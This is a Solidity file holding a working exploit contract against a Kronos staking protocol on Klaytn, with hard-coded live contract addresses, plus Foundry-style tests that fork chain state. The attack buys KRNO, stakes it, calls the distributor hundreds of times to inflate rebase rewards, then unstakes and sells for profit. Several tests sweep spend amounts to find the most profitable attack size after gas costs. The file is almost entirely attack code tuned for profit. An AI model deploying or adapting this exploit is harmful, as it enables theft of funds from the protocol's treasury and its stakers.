// SPDX-License-Identifier: MIT
pragma solidity ^0.8.25;

interface IERC20X {
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}
interface IStakingX {
    function stake(uint256 _amount, address _recipient) external returns (bool);
    function claim(address _recipient) external;
    function unstake(uint256 _amount, bool _trigger) external;
    function rebase() external;
    function warmupPeriod() external view returns (uint256);
}
interface IDistributorX {
    function distribute() external returns (bool);
    function nextRewardAt(uint256 rate) external view returns (uint256);
    function info(uint256 i) external view returns (uint256 rate, address recipient);
}
interface ITreasuryX {
    function excessReserves() external view returns (uint256);
    function totalReserves() external view returns (uint256);
}
interface IRouterX {
    struct SwapParams {
        address to;
        address[] path;
        address[] pool;
        uint256 deadline;
    }
    function getAmountsOut(uint256 amountIn, address[] calldata path, address[] calldata pool) external view returns (uint256[] memory);
    function getAmountsIn(uint256 amountOut, address[] calldata path, address[] calldata pool) external view returns (uint256[] memory);
    function swapExactETHForTokens(uint256 amountOutMin, SwapParams calldata p) external payable returns (uint256[] memory);
    function swapExactTokensForETH(uint256 amountIn, uint256 amountOutMin, SwapParams calldata p) external returns (uint256[] memory);
}
interface Vm {
    function deal(address who, uint256 newBalance) external;
    function snapshot() external returns (uint256);
    function revertTo(uint256) external returns (bool);
}

contract KronosAttacker {
    address constant STAKING = 0x39281362641Da798De3801B23BFBA19155B57f13;
    address constant SKRONOS = 0x6555F93f608980526B5cA79b3bE2d4EdadB5C562;
    address constant KRNO = 0xD676e57Ca65b827fEb112AD81Ff738E7B6c1048d;
    address constant DISTRIBUTOR = 0x9DeA4aCBD3DAa3807BfAF27d75E1D91f0CABad70;
    address constant ROUTER = 0xe0fbB27D0E7F3a397A67a9d4864D4f4DD7cF8cB9;
    address constant WKLAY = 0x19Aac5f612f524B754CA7e7c41cbFa2E981A4432;

    receive() external payable {}

    function attack(uint256 nDistribute, address payable beneficiary)
        external payable
        returns (uint256 spent, uint256 krnoBought, uint256 krnoAfterUnstake, uint256 klayReceived)
    {
        spent = msg.value;
        IRouterX r = IRouterX(ROUTER);
        address[] memory pathBuy = new address[](2);
        pathBuy[0] = WKLAY; pathBuy[1] = KRNO;
        address[] memory pool = new address[](1);
        pool[0] = address(0);
        uint256[] memory out = r.swapExactETHForTokens{value: msg.value}(
            0, IRouterX.SwapParams({to: address(this), path: pathBuy, pool: pool, deadline: block.timestamp})
        );
        krnoBought = out[1];
        IERC20X(KRNO).approve(STAKING, type(uint256).max);
        IStakingX(STAKING).stake(krnoBought, address(this));
        for (uint256 i = 0; i < nDistribute; i++) {
            IDistributorX(DISTRIBUTOR).distribute();
        }
        IStakingX(STAKING).rebase();
        IStakingX(STAKING).rebase();
        IStakingX(STAKING).claim(address(this));
        uint256 sK = IERC20X(SKRONOS).balanceOf(address(this));
        IERC20X(SKRONOS).approve(STAKING, type(uint256).max);
        IStakingX(STAKING).unstake(sK, false);
        krnoAfterUnstake = IERC20X(KRNO).balanceOf(address(this));
        IERC20X(KRNO).approve(ROUTER, type(uint256).max);
        address[] memory pathSell = new address[](2);
        pathSell[0] = KRNO; pathSell[1] = WKLAY;
        uint256[] memory sellOut = r.swapExactTokensForETH(
            krnoAfterUnstake, 0,
            IRouterX.SwapParams({to: beneficiary, path: pathSell, pool: pool, deadline: block.timestamp})
        );
        klayReceived = sellOut[sellOut.length - 1];
    }
}

contract KronosFreshTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant STAKING = 0x39281362641Da798De3801B23BFBA19155B57f13;
    address constant KRNO = 0xD676e57Ca65b827fEb112AD81Ff738E7B6c1048d;
    address constant DISTRIBUTOR = 0x9DeA4aCBD3DAa3807BfAF27d75E1D91f0CABad70;
    address constant TREASURY = 0x03c812eE50e244909efE72e8c729976ACc5C16bb;
    address constant ROUTER = 0xe0fbB27D0E7F3a397A67a9d4864D4f4DD7cF8cB9;
    address constant WKLAY = 0x19Aac5f612f524B754CA7e7c41cbFa2E981A4432;
    uint256 constant GAS_PRICE = 27_500_000_000;

    event log_named_uint(string key, uint256 val);
    receive() external payable {}

    function setUp() public {
        vm.deal(address(this), 100000 ether);
    }

    function testAttackAtFreshPin() public {
        address[] memory path = new address[](2);
        path[0] = WKLAY; path[1] = KRNO;
        address[] memory pool = new address[](1);
        pool[0] = address(0);
        uint256 spend = IRouterX(ROUTER).getAmountsIn(3500e9, path, pool)[0];
        emit log_named_uint("quote_spend_3500_KLAY_wei", spend);
        emit log_named_uint("KRNO_totalSupply_pre", IERC20X(KRNO).totalSupply());
        emit log_named_uint("staking_KRNO_pre", IERC20X(KRNO).balanceOf(STAKING));
        emit log_named_uint("excessReserves_pre", ITreasuryX(TREASURY).excessReserves());
        uint256 b0 = address(this).balance;
        uint256 g0 = gasleft();
        KronosAttacker a = new KronosAttacker();
        (uint256 spent, uint256 bought, uint256 afterUnstake, uint256 sold) = a.attack{value: spend}(307, payable(address(this)));
        uint256 gasUsed = g0 - gasleft();
        uint256 net = address(this).balance - b0;
        emit log_named_uint("spent_wei", spent);
        emit log_named_uint("bought_raw", bought);
        emit log_named_uint("afterUnstake_raw", afterUnstake);
        emit log_named_uint("sold_wei", sold);
        emit log_named_uint("net_before_gas_wei", net);
        emit log_named_uint("gas_used", gasUsed);
        emit log_named_uint("gas_cost_wei", gasUsed * GAS_PRICE);
        emit log_named_uint("net_after_gas_wei", net - gasUsed * GAS_PRICE);
        emit log_named_uint("KRNO_totalSupply_post", IERC20X(KRNO).totalSupply());
        emit log_named_uint("staking_KRNO_post", IERC20X(KRNO).balanceOf(STAKING));
        emit log_named_uint("excessReserves_post", ITreasuryX(TREASURY).excessReserves());
        assertEq(bought, 3500e9);
        assertGt(afterUnstake, bought);
        assertGt(net, 0);
    }

    function testOptimize() public {
        uint256[22] memory spendsEth = [uint256(5),10,15,20,25,30,35,40,45,50,55,60,65,70,80,90,100,120,150,200,300,500];
        for (uint256 i = 0; i < spendsEth.length; i++) {
            uint256 spend = spendsEth[i] * 1 ether;
            uint256 snap = vm.snapshot();
            vm.deal(address(this), spend);
            uint256 g0 = gasleft();
            KronosAttacker a = new KronosAttacker();
            (uint256 spent, uint256 bought, uint256 afterUnstake, uint256 sold) = a.attack{value: spend}(307, payable(address(this)));
            uint256 gasUsed = g0 - gasleft();
            uint256 net = address(this).balance - 0; // after starts from spend, ends sold => balance = sold
            uint256 netBefore = sold - spent;
            uint256 gasCost = gasUsed * GAS_PRICE;
            emit log_named_uint("spend_eth", spendsEth[i]);
            emit log_named_uint("net_before_gas_wei", netBefore);
            emit log_named_uint("gas_cost_wei", gasCost);
            emit log_named_uint("net_after_gas_wei", netBefore + gasCost > netBefore ? netBefore - gasCost : 0);
            emit log_named_uint("sold_wei", sold);
            emit log_named_uint("krno_after", afterUnstake);
            vm.revertTo(snap);
        }
    }


    function testOptimizeWide() public {
        uint256[16] memory spendsMilliEth = [uint256(100),200,500,1000,2000,5000,10000,20000,50000,100000,200000,500000,1000000,2000000,5000000,10000000];
        for (uint256 i = 0; i < spendsMilliEth.length; i++) {
            uint256 spend = spendsMilliEth[i] * 1 ether / 1000; // 0.1 .. 10000 KLAY
            uint256 snap = vm.snapshot();
            vm.deal(address(this), spend);
            uint256 g0 = gasleft();
            KronosAttacker a = new KronosAttacker();
            (uint256 spent, , , uint256 sold) = a.attack{value: spend}(307, payable(address(this)));
            uint256 gasUsed = g0 - gasleft();
            uint256 netBefore = sold - spent;
            uint256 gasCost = gasUsed * GAS_PRICE;
            emit log_named_uint("spend_milli_klay", spendsMilliEth[i]);
            emit log_named_uint("net_before_gas_wei", netBefore);
            emit log_named_uint("gas_cost_wei", gasCost);
            if (netBefore > gasCost) emit log_named_uint("net_after_gas_wei", netBefore - gasCost);
            else emit log_named_uint("net_after_gas_wei", 0);
            emit log_named_uint("sold_wei", sold);
            vm.revertTo(snap);
        }
    }


    function testOptimizePeak() public {
        uint256[12] memory spendsEth = [uint256(250),275,300,325,350,375,400,425,450,475,500,600];
        for (uint256 i = 0; i < spendsEth.length; i++) {
            uint256 spend = spendsEth[i] * 1 ether;
            uint256 snap = vm.snapshot();
            vm.deal(address(this), spend);
            uint256 g0 = gasleft();
            KronosAttacker a = new KronosAttacker();
            (uint256 spent, , , uint256 sold) = a.attack{value: spend}(307, payable(address(this)));
            uint256 gasUsed = g0 - gasleft();
            uint256 netBefore = sold - spent;
            uint256 gasCost = gasUsed * GAS_PRICE;
            emit log_named_uint("spend_klay", spendsEth[i]);
            emit log_named_uint("net_before_gas_wei", netBefore);
            emit log_named_uint("gas_cost_wei", gasCost);
            emit log_named_uint("net_after_gas_wei", netBefore - gasCost);
            emit log_named_uint("sold_wei", sold);
            vm.revertTo(snap);
        }
    }


    function testOptimal400() public {
        uint256 spend = 400 ether;
        vm.deal(address(this), spend);
        uint256 b0 = address(this).balance;
        uint256 g0 = gasleft();
        KronosAttacker a = new KronosAttacker();
        (uint256 spent, uint256 bought, uint256 afterUnstake, uint256 sold) = a.attack{value: spend}(307, payable(address(this)));
        uint256 gasUsed = g0 - gasleft();
        uint256 net = address(this).balance - b0; // sold - spent
        emit log_named_uint("spend_wei", spent);
        emit log_named_uint("bought_raw", bought);
        emit log_named_uint("afterUnstake_raw", afterUnstake);
        emit log_named_uint("sold_wei", sold);
        emit log_named_uint("net_before_gas_wei", net);
        emit log_named_uint("gas_used", gasUsed);
        emit log_named_uint("gas_cost_wei", gasUsed * GAS_PRICE);
        emit log_named_uint("net_after_gas_wei", net - gasUsed * GAS_PRICE);
        emit log_named_uint("KRNO_totalSupply_post", IERC20X(KRNO).totalSupply());
        emit log_named_uint("excessReserves_post", ITreasuryX(TREASURY).excessReserves());
        emit log_named_uint("sKRNO_totalSupply_post", IERC20X(0x6555F93f608980526B5cA79b3bE2d4EdadB5C562).totalSupply());
    }

    function testBacklogCap() public {
        uint256 ok = 0;
        for (uint256 i = 0; i < 350; i++) {
            (bool success,) = DISTRIBUTOR.call(abi.encodeWithSignature("distribute()"));
            if (!success) break;
            ok++;
        }
        emit log_named_uint("max_successful_distribute_from_fresh", ok);
        emit log_named_uint("KRNO_totalSupply_after_cap", IERC20X(KRNO).totalSupply());
        emit log_named_uint("excessReserves_after_cap", ITreasuryX(TREASURY).excessReserves());
        (uint256 rate,) = IDistributorX(DISTRIBUTOR).info(0);
        emit log_named_uint("nextReward_after_cap", IDistributorX(DISTRIBUTOR).nextRewardAt(rate));
    }

    function assertEq(uint256 a, uint256 b) internal pure { require(a == b, "assertEq"); }
    function assertGt(uint256 a, uint256 b) internal pure { require(a > b, "assertGt"); }
}
